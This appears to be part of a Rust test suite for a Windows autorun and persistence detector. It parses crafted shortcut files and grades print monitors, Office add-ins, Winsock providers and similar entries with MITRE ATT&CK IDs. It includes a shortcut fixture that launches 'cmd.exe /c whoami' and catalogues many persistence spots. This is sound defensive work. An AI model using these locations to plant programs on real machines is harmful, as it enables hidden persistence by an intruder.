            net.extend(v.to_le_bytes());
        }
        net.extend(share);
        net.push(0);
        net.extend(b"sync.cmd\0");
        assert_eq!(parse_shortcut(&shortcut_bytes(0x02 | 0x80, &net, None, &[])).unwrap().target, r"\\srv\tools\sync.cmd");
        // No location block: the target written with an environment variable, in an extra block.
        let mut env = vec![0x14, 0x03, 0, 0, 0x01, 0, 0, 0xA0];
        let mut ansi = br"%windir%\system32\cmd.exe".to_vec();
        ansi.resize(260, 0);
        env.extend(&ansi);
        let mut wide: Vec<u8> = r"%windir%\system32\cmd.exe".encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        wide.resize(520, 0);
        env.extend(&wide);
        let by_variable = parse_shortcut(&shortcut_bytes(0x20 | 0x80 | 0x200, &[], Some("/c whoami"), &env)).unwrap();
        assert_eq!((by_variable.target.as_str(), by_variable.arguments.as_str()), (r"%windir%\system32\cmd.exe", "/c whoami"));
        // A Windows Installer shortcut names a product, not a file: said, not guessed.
        let mut msi = vec![0x14, 0x03, 0, 0, 0x06, 0, 0, 0xA0];
        msi.resize(0x314, b'x');
        assert_eq!(parse_shortcut(&shortcut_bytes(0x80, &[], None, &msi)).unwrap(), Shortcut { target: String::new(), arguments: String::new(), installer: true });
        // Not a shortcut, and a shortcut cut short anywhere: no answer, and no crash.
        assert_eq!(parse_shortcut(b"MZ\x90\x00 not a shortcut at all, only a program file's first bytes padded out to be long enough"), None);
        for file in [&local, &net_file(&net), &shortcut_bytes(0x20 | 0x80 | 0x200, &[], Some("/c whoami"), &env)] {
            for cut in 0..file.len() {
                let _ = parse_shortcut(&file[..cut]);
            }
        }
        assert_eq!(parse_shortcut(&local[..75]), None);
    }

    fn net_file(info: &[u8]) -> Vec<u8> {
        shortcut_bytes(0x02 | 0x80, info, None, &[])
    }

    #[test]
    fn switches_markers_and_quiet_places() {
        // The startup list's switch, as stored on a real PC: 02 and 06 are on, 03 and 07 off.
        assert_eq!([&[2u8, 0, 0, 0][..], &[6, 0, 0, 0], &[3, 0, 0, 0, 0xB7, 0x97], &[7, 0, 0, 0], &[]].map(switched_off), [false, false, true, true, false]);
        // Active Setup values seen on a real PC: three start a program, two are only markers.
        assert_eq!(
            [r"%SystemRoot%\system32\unregmp2.exe /ShowWMP", r#""C:\Program Files\Google\Chrome\Application\chrmstp.exe" --configure-user-settings"#, r"C:\Windows\System32\Rundll32.exe C:\Windows\System32\mscories.dll,Install", "rundll32 x.dll,Go", "U", "/UserInstall", ""].map(names_a_program),
            [true, true, true, true, false, false, false]
        );
        let lib = |kind: &'static str, name: &str, target: &str, signature: &'static str, signer: Option<&str>, enabled: bool| Autorun { kind, name: name.into(), scope: "machine".into(), command: target.into(), target: target.into(), exists: Some(true), signature, signer: signer.map(str::to_string), enabled, ..Default::default() };
        let user = |kind: &'static str, target: &str, signature: &'static str, signer: Option<&str>| Autorun { scope: "user S-1-5-21-1-2-3-1001".into(), ..lib(kind, if kind == "screensaver" { "SCRNSAVE.EXE" } else { "UserInitMprLogonScript" }, target, signature, signer, true) };
        // Windows' own, a printer maker's signed monitor, and a switched-off time provider say nothing alarming.
        let calm = Facts {
            autoruns: vec![
                lib("print monitor", "Local Port", r"C:\Windows\System32\localspl.dll", "catalog", Some("Microsoft Windows"), true),
                lib("print monitor", "HP Port", r"C:\Windows\System32\hpmon.dll", "embedded", Some("HP Inc."), true),
                lib("time provider", "Old", r"C:\Windows\System32\old.dll", "unsigned", None, false),
                lib("netsh helper", "2", r"C:\Windows\System32\ifmon.dll", "catalog", Some("Microsoft Windows"), true),
                user("screensaver", r"C:\Windows\System32\scrnsave.scr", "catalog", Some("Microsoft Windows")),
                Autorun { enabled: false, state: "switched off in the startup list", ..lib("run key", "Tool", r"C:\Users\ann\AppData\Local\tool.exe", "unsigned", None, true) },
            ],
            ..Default::default()
        };
        let got = judge(&calm);
        assert_eq!(got.iter().map(|x| (x.id, x.severity, x.attack, x.evidence.as_str())).collect::<Vec<_>>(), [("HF-PERS-PRINT-MONITOR", Severity::Low, "T1547.010", r"HP Port: C:\Windows\System32\hpmon.dll (signed by HP Inc.)")]);
        // The same places holding something nobody vouches for.
        let loud = Facts {
            autoruns: vec![
                lib("print monitor", "HP Port", r"C:\Windows\System32\hpmon.dll", "embedded", Some("HP Inc."), true),
                lib("print monitor", "Updater", r"C:\Windows\System32\upd.dll", "unsigned", None, true),
                lib("print processor", "winprint2", r"C:\Windows\System32\spool\prtprocs\x64\wp2.dll", "untrusted", Some("Somebody"), true),
                lib("time provider", "TimeSync", r"C:\ProgramData\ts.dll", "embedded", Some("Example Ltd"), true),
                lib("netsh helper", "helper", r"C:\Windows\System32\nh.dll", "unsigned", None, true),
                user("logon script", r"C:\Users\ann\AppData\Roaming\start.bat", "not checked", None),
                user("screensaver", r"C:\Users\ann\AppData\Roaming\saver.scr", "unsigned", None),
            ],
            ..Default::default()
        };
        let got = judge(&loud);
        assert_eq!(
            got.iter().map(|x| (x.id, x.severity, x.attack)).collect::<Vec<_>>(),
            [
                ("HF-PERS-PRINT-MONITOR", Severity::High, "T1547.010"),
                ("HF-PERS-PRINT-PROCESSOR", Severity::High, "T1547.012"),
                // Signed, but loaded from a folder every user's programs can write to.
                ("HF-PERS-TIME-PROVIDER", Severity::High, "T1547.003"),
                ("HF-PERS-NETSH-HELPER", Severity::High, "T1546.007"),
                ("HF-PERS-LOGON-SCRIPT", Severity::Medium, "T1037.001"),
                ("HF-PERS-SCREENSAVER", Severity::Medium, "T1546.002"),
            ]
        );
        assert_eq!(got[0].evidence, r"HP Port: C:\Windows\System32\hpmon.dll (signed by HP Inc.) | Updater: C:\Windows\System32\upd.dll (unsigned)");
        assert_eq!(got[4].evidence, r"logon script UserInitMprLogonScript [user S-1-5-21-1-2-3-1001]: C:\Users\ann\AppData\Roaming\start.bat");
        assert_eq!(got[5].evidence, r"screensaver SCRNSAVE.EXE [user S-1-5-21-1-2-3-1001]: C:\Users\ann\AppData\Roaming\saver.scr (unsigned)");
    }

    #[test]
    fn shortcuts_named_only_by_shell_items() {
        // The layout seen on a real PC (a motherboard maker's Start Menu shortcut): no location
        // block, only This PC, the drive, folders and the file, each folder with a short name
        // and, in a block of its own, the long one.
        let item = |kind: u8, short: &str, long: Option<&str>| -> Vec<u8> {
            let mut i = vec![0, 0, kind, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0x10, 0];
            i.extend(short.bytes());
            i.push(0);
            if i.len() % 2 == 1 {
                i.push(0);
            }
            if let Some(long) = long {
                let name: Vec<u8> = long.encode_utf16().chain([0]).flat_map(|u| u.to_le_bytes()).collect();
                let mut block = vec![0, 0, 9, 0, 0x04, 0x00, 0xEF, 0xBE, 0, 0, 0, 0, 0, 0, 0, 0, 0x2E, 0];
                block.resize(0x2E, 0);
                block.extend(name);
                block.extend([0, 0]);
                let size = (block.len() as u16).to_le_bytes();
                (block[0], block[1]) = (size[0], size[1]);
                i.extend(block);
            }
            let size = (i.len() as u16).to_le_bytes();
            (i[0], i[1]) = (size[0], size[1]);
            i
        };
        let list = |items: &[Vec<u8>]| -> Vec<u8> {
            let mut l: Vec<u8> = items.concat();
            l.extend([0, 0]);
            let mut out = (l.len() as u16).to_le_bytes().to_vec();
            out.extend(l);
            out
        };
        let root = vec![0x14, 0, 0x1F, 0x50, 0xE0, 0x4F, 0xD0, 0x20, 0xEA, 0x3A, 0x69, 0x10, 0xA2, 0xD8, 0x08, 0x00, 0x2B, 0x30, 0x30, 0x9D];
        let mut drive = vec![0x19, 0, 0x2F, b'C', b':', b'\\'];
        drive.resize(0x19, 0);
        let items = list(&[root.clone(), drive, item(0x31, "PROGRA~1", Some("Program Files")), item(0x31, "Maker", None), item(0x32, "RUNNER~1.EXE", Some("Runner Program.exe"))]);
        let got = parse_shortcut(&shortcut_bytes(0x01 | 0x80, &items, None, &[])).unwrap();
        assert_eq!(got, Shortcut { target: r"C:\Program Files\Maker\Runner Program.exe".into(), arguments: String::new(), installer: false });
        // A list that is not drive, folders, file (here: the root and a file with no drive) is not made into a path.
        assert_eq!(parse_shortcut(&shortcut_bytes(0x01 | 0x80, &list(&[root, item(0x32, "x.exe", None)]), None, &[])).unwrap().target, "");
        // A location block, where there is one, is what counts.
        let mut both = items.clone();
        both.extend(local_info(r"D:\real.exe"));
        assert_eq!(parse_shortcut(&shortcut_bytes(0x01 | 0x02 | 0x80, &both, None, &[])).unwrap().target, r"D:\real.exe");
        let whole = shortcut_bytes(0x01 | 0x80, &items, None, &[]);
        for cut in 0..whole.len() {
            let _ = parse_shortcut(&whole[..cut]);
        }
    }

    #[test]
    fn office_addins_and_startup_files() {
        assert_eq!([file_url("file:///C:/Program Files/V/addin.dll"), file_url("FILE:///D:/a%20b/x.vsto"), file_url(r"C:\x\y.dll"), file_url("")], [r"C:\Program Files\V\addin.dll".to_string(), r"D:\a b\x.vsto".into(), r"C:\x\y.dll".into(), String::new()]);
        // LoadBehavior as seen on a real PC: 2 and 3 load with the program, 8, 9 and 16 when asked for, 0 and 1 not.
        assert_eq!([Some(2), Some(3), Some(9), Some(16), Some(0), Some(1), None].map(addin_loads_at_start), [true, true, false, false, false, false, false]);
        assert_eq!([Some(3), Some(9), Some(0), None].map(addin_load_words), ["loads when the Office program starts", "loads when it is asked for", "switched off", "no load setting"]);
        let addin = |name: &str, target: &str, signature: &'static str, signer: Option<&str>, enabled: bool| Autorun { kind: "office add-in", name: name.into(), scope: "machine".into(), command: target.into(), target: target.into(), exists: Some(true), signature, signer: signer.map(str::to_string), enabled, ..Default::default() };
        // Office's own, one that loads only when asked for, and a leftover that names no library: nothing said.
        let own = Facts { autoruns: vec![addin("Outlook: OneNote notes", r"C:\Program Files\Microsoft Office\root\Office16\ONBttnOL.dll", "embedded", Some("Microsoft Corporation"), true), addin("Word: Other", r"C:\Program Files\V\w.dll", "embedded", Some("Vendor Inc"), false), Autorun { command: String::new(), target: String::new(), exists: None, ..addin("Outlook: Gone", "", "not checked", None, false) }], ..Default::default() };
        assert!(judge(&own).is_empty(), "{:?}", judge(&own).iter().map(|x| x.id).collect::<Vec<_>>());
        // Another maker's, loading at start: listed. An unsigned one is also among the unsigned programs.
        let other = Facts {
            autoruns: vec![
                addin("Outlook: Meetings (Vendor.Addin)", r"C:\Program Files\V\m.dll", "embedded", Some("Vendor Inc"), true),
                addin("Excel: Helper", r"C:\Users\ann\AppData\Local\h\h.dll", "unsigned", None, true),
                Autorun { kind: "office startup file", name: "Word: normal2.dotm".into(), location: r"C:\Users\ann\AppData\Roaming\Microsoft\Word\STARTUP".into(), scope: "user folder ann".into(), exists: Some(true), signature: "not checked", enabled: true, ..Default::default() },
            ],
            ..Default::default()
        };
        let got = judge(&other);
        assert_eq!(got.iter().map(|x| (x.id, x.severity, x.attack)).collect::<Vec<_>>(), [("HF-PERS-OFFICE-ADDIN", Severity::Info, "T1137.006"), ("HF-PERS-OFFICE-STARTUP-FILE", Severity::Medium, "T1137"), ("HF-PERS-UNSIGNED", Severity::Medium, "T1547.001")]);
        assert_eq!(got[0].evidence, r"Excel: Helper [machine]: C:\Users\ann\AppData\Local\h\h.dll (unsigned) | Outlook: Meetings (Vendor.Addin) [machine]: C:\Program Files\V\m.dll (signed by Vendor Inc)");
        assert_eq!(got[1].evidence, r"Word: normal2.dotm in C:\Users\ann\AppData\Roaming\Microsoft\Word\STARTUP [user folder ann]");
    }

    #[test]
    fn winsock_providers_and_shell_extensions() {
        // A transport provider's catalog entry as Windows stores it: the path, zero bytes, then the protocol's description.
        let mut item = br"%SystemRoot%\system32\mswsock.dll".to_vec();
        item.resize(888, 0);
        item[376..384].copy_from_slice(&[b'T', 0, b'C', 0, b'P', 0, 0, 0]);
        assert_eq!(winsock_library(&item).as_deref(), Some(r"%SystemRoot%\system32\mswsock.dll"));
        assert_eq!((winsock_library(&[0u8; 888]), winsock_library(&[]), winsock_library(&[0xFF, 0xFE, 0x41, 0])), (None, None, None));
        let lib = |kind: &'static str, name: &str, target: &str, signature: &'static str, signer: Option<&str>| Autorun { kind, name: name.into(), scope: "machine".into(), command: target.into(), target: target.into(), exists: Some(true), signature, signer: signer.map(str::to_string), enabled: true, ..Default::default() };
        // Windows' own of both kinds say nothing.
        let own = Facts { autoruns: vec![lib("winsock provider", "network protocols: 14 protocol(s)", r"C:\Windows\System32\mswsock.dll", "catalog", Some("Microsoft Windows")), lib("shell extension", "Sharing (right-click menus)", r"C:\Windows\System32\ntshrui.dll", "catalog", Some("Microsoft Windows")), lib("shell extension", " OneDrive1 (icon marks)", r"C:\Program Files\Microsoft OneDrive\FileSyncShell64.dll", "embedded", Some("Microsoft Corporation"))], ..Default::default() };
        assert!(judge(&own).is_empty(), "{:?}", judge(&own).iter().map(|x| x.id).collect::<Vec<_>>());
        // Another maker's signed provider is Low (seen on a real PC: a name-lookup provider of a
        // music program's network service); an unsigned one is High. A signed shell extension is
        // a list entry; an unsigned one is also among the unsigned programs.
        let other = Facts {
            autoruns: vec![
                lib("winsock provider", "name lookups: mdnsNSP", r"C:\Program Files\Maker\mdnsNSP.dll", "embedded", Some("Maker Inc.")),
                lib("shell extension", "Archiver (right-click menus)", r"C:\Program Files\Arc\arc.dll", "unsigned", None),
                lib("shell extension", "GfxContext (right-click menus)", r"C:\Windows\System32\DriverStore\FileRepository\g.inf_amd64_1\gfx.dll", "embedded", Some("Graphics Corp")),
            ],
            ..Default::default()
        };
        let got = judge(&other);
        assert_eq!(got.iter().map(|x| (x.id, x.severity, x.attack)).collect::<Vec<_>>(), [("HF-PERS-WINSOCK-PROVIDER", Severity::Low, "T1546"), ("HF-PERS-SHELL-EXTENSION", Severity::Info, "T1546"), ("HF-PERS-UNSIGNED", Severity::Medium, "T1547.001")]);
        assert_eq!((got[0].title.as_str(), got[0].evidence.as_str()), ("A Winsock provider that is not part of Windows is registered", r"name lookups: mdnsNSP: C:\Program Files\Maker\mdnsNSP.dll (signed by Maker Inc.)"));
        assert_eq!(got[1].evidence, r"Archiver (right-click menus) [machine]: C:\Program Files\Arc\arc.dll (unsigned) | GfxContext (right-click menus) [machine]: C:\Windows\System32\DriverStore\FileRepository\g.inf_amd64_1\gfx.dll (signed by Graphics Corp)");
        let loud = judge(&Facts { autoruns: vec![lib("winsock provider", "network protocols: 1 protocol(s)", r"C:\ProgramData\x\lsp.dll", "unsigned", None)], ..Default::default() });
        assert_eq!(loud.iter().map(|x| (x.id, x.severity)).collect::<Vec<_>>(), [("HF-PERS-WINSOCK-PROVIDER", Severity::High)]);
    }
}
